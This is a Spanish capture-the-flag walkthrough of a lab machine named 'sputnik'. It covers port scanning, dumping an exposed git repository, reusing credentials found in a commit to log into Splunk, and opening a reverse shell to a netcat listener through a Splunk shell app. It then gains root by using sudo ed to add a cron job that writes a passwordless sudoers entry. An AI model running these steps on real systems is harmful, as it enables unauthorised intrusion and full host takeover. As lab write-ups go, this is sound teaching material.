Con un primer escaneo vemos los siguientes puertos abiertos:

	root@kali:~# nmap -p- 172.31.255.104
	Starting Nmap 7.70SVN ( https://nmap.org ) at 2019-05-19 22:11 CEST
	Nmap scan report for 172.31.255.104
	Host is up (0.00022s latency).
	Not shown: 65531 closed ports
	PORT      STATE SERVICE
	8089/tcp  open  unknown
	8191/tcp  open  limnerpressure
	55555/tcp open  unknown
	61337/tcp open  unknown
	MAC Address: 6C:40:08:BB:1C:56 (Apple)

	Nmap done: 1 IP address (1 host up) scanned in 8.13 seconds


	root@kali:~# nmap -A 172.31.255.104
	Starting Nmap 7.70SVN ( https://nmap.org ) at 2019-05-19 22:11 CEST
	Nmap scan report for 172.31.255.104
	Host is up (0.0031s latency).
	Not shown: 998 closed ports
	PORT      STATE SERVICE VERSION
	8089/tcp  open  ssl
	55555/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
	| http-git: 
	|   172.31.255.104:55555/.git/
	|     Git repository found!
	|_    Repository description: Unnamed repository; edit this file 'description' to name the...
	|_http-server-header: Apache/2.4.29 (Ubuntu)
	|_http-title: Flappy Bird Game
	MAC Address: 6C:40:08:BB:1C:56 (Apple)
	Device type: general purpose
	Running: Linux 3.X|4.X
	OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
	OS details: Linux 3.2 - 4.9
	Network Distance: 1 hop

	TRACEROUTE
	HOP RTT     ADDRESS
	1   3.09 ms 172.31.255.104

	OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
	Nmap done: 1 IP address (1 host up) scanned in 13.73 seconds


En el puerto 8089 encontramos un servicio web llamado splunkd:

	https://172.31.255.104:8089/
	Splunk Atom Feed: splunkd

En el puerto 55555 aparece un juego:

	http://172.31.255.104:55555/
	What's your highest score?


El puerto 8191 parece mongodb?

	http://172.31.255.104:8191/
	It looks like you are trying to access MongoDB over HTTP on the native driver port.


En el puerto 61337 esta ejecutándose splunk:


	http://172.31.255.104:61337/en-US/account/login?return_to=%2Fen-US%2F


Vamos a reconstruir el repositorio git:

	 2025  ./gitdumper.sh http://172.31.255.104:55555/.git/ /tmp/dumper
	 2026  mkdir /tmp/extractor
	 2027  ../Extractor/extractor.sh /tmp/dumper /tmp/extractor

Revisando los commits del repositorio github, encontramos lo siguiente:

	https://github.com/ameerpornillos/flappy/commit/99e27515fca6dcbb65c9146ea4ec08ff86a0d3e0

	sputnik:ameer_says_thank_you_and_good_job
	￼	oh my copy pasted wrong info..


Probamos estas credenciales con splunk y estamos dentro:

	http://172.31.255.104:61337/en-US/app/launcher/home

Ponemos a escuchar nuestro kali por el puerto 4444:

	root@kali:~# nc -vlp 4444
	listening on [any] 4444 ...

Nos descargamos la shell de splunk:
	https://github.com/TBGSecurity/splunk_shells/archive/1.2.tar.gz

Accedemos a splunk al apartado my apps y instalamos el paquete anterior. Ahora desde el apartado search ejecutamos:

	| revshell std 172.31.255.129 4444

Y ya tendremos nuestra shell en el netcat:

	root@kali:~# nc -vlp 4444
	listening on [any] 4444 ...

	172.31.255.104: inverse host lookup failed: Unknown host
	connect to [172.31.255.129] from (UNKNOWN) [172.31.255.104] 59678
	id
	uid=1001(splunk) gid=1001(splunk) groups=1001(splunk)

Si intentamos escalar con sudo su:

	splunk@sputnik:/tmp/kernelpop$ sudo su
	Sorry, user splunk is not allowed to execute '/bin/su' as root on sputnik.

Con sudo -l encontramos un binario que podemos ejecutar como root, el password que hemos utilizado es el mismo que hemos encontrado en el repositorio git:

	splunk@sputnik:/tmp/kernelpop$ sudo -l
	[sudo] password for splunk: 
	Sorry, try again.
	[sudo] password for splunk: 
	Matching Defaults entries for splunk on sputnik:
	    env_reset, mail_badpass,
	    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

	User splunk may run the following commands on sputnik:
	    (root) /bin/ed


Creamos el siguiente script:

	splunk@sputnik:/tmp$ cat script.sh 
	#!/bin/bash
	echo "splunk ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/splunk
	chmod 0440 /etc/sudoers.d/splunk

Damos permisos de ejecución:

	splunk@sputnik:/tmp$ chmod +x script.sh

Lo metemos en el crontab:

	splunk@sputnik:/tmp$ sudo ed /etc/crontab 
	722
	a
	* *    * * *   root   /bin/sh /tmp/script.sh
	.
	wq
	767

Comprobamos los cambios:

	splunk@sputnik:/tmp$ cat /etc/crontab 
	# /etc/crontab: system-wide crontab
	# Unlike any other crontab you don't have to run the `crontab'
	# command to install the new version when you edit this file
	# and files in /etc/cron.d. These files also have username fields,
	# that none of the other crontabs do.

	SHELL=/bin/sh
	PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

	# m h dom mon dow user  command
	17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
	25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
	47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
	52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
	#
	* *    * * *   root   /bin/sh /tmp/script.sh

Hacemos login con sudo su:

	splunk@sputnik:/tmp$ sudo su                  
	root@sputnik:/tmp# 

Y encontramos la flag:


	root@sputnik:/tmp# cd /root
	root@sputnik:~# ls
	flag.txt
	root@sputnik:~# cat flag.txt 
	 _________________________________________
	/ Congratulations!                        \
	|                                         |
	| You did it!                             |
	|                                         |
	| Thank you for trying out this challenge |
	| and hope that you learn a thing or two. |
	|                                         |
	| Check the flag below.                   |
	|                                         |
	| flag_is{w1th_gr34t_p0w3r_c0m35_w1th_gr3 |
	| 4t_r3sp0ns1b1l1ty}                      |
	|                                         |
	| Hope you enjoy solving this challenge.  |
	| :D                                      |
	|                                         |
	\ - ameer (from hackstreetboys)           /
	 -----------------------------------------
	      \                    / \  //\
	       \    |\___/|      /   \//  \\
		    /0  0  \__  /    //  | \ \    
		   /     /  \/_/    //   |  \  \  
		   @_^_@'/   \/_   //    |   \   \ 
		   //_^_/     \/_ //     |    \    \
		( //) |        \///      |     \     \
	      ( / /) _|_ /   )  //       |      \     _\
	    ( // /) '/,_ _ _/  ( ; -.    |    _ _\.-~        .-~~~^-.
	  (( / / )) ,-{        _      `-.|.-~-.           .~         `.
	 (( // / ))  '/\      /                 ~-. _ .-~      .-~^-.  \
	 (( /// ))      `.   {            }                   /      \  \
	  (( / ))     .----~-.\        \-'                 .~         \  `. \^-.
		     ///.----..>        \             _ -~             `.  ^-`  ^-_
		       ///-._ _ _ _ _ _ _}^ - - - - ~                     ~-- ,.-~
		                                                          /.-~

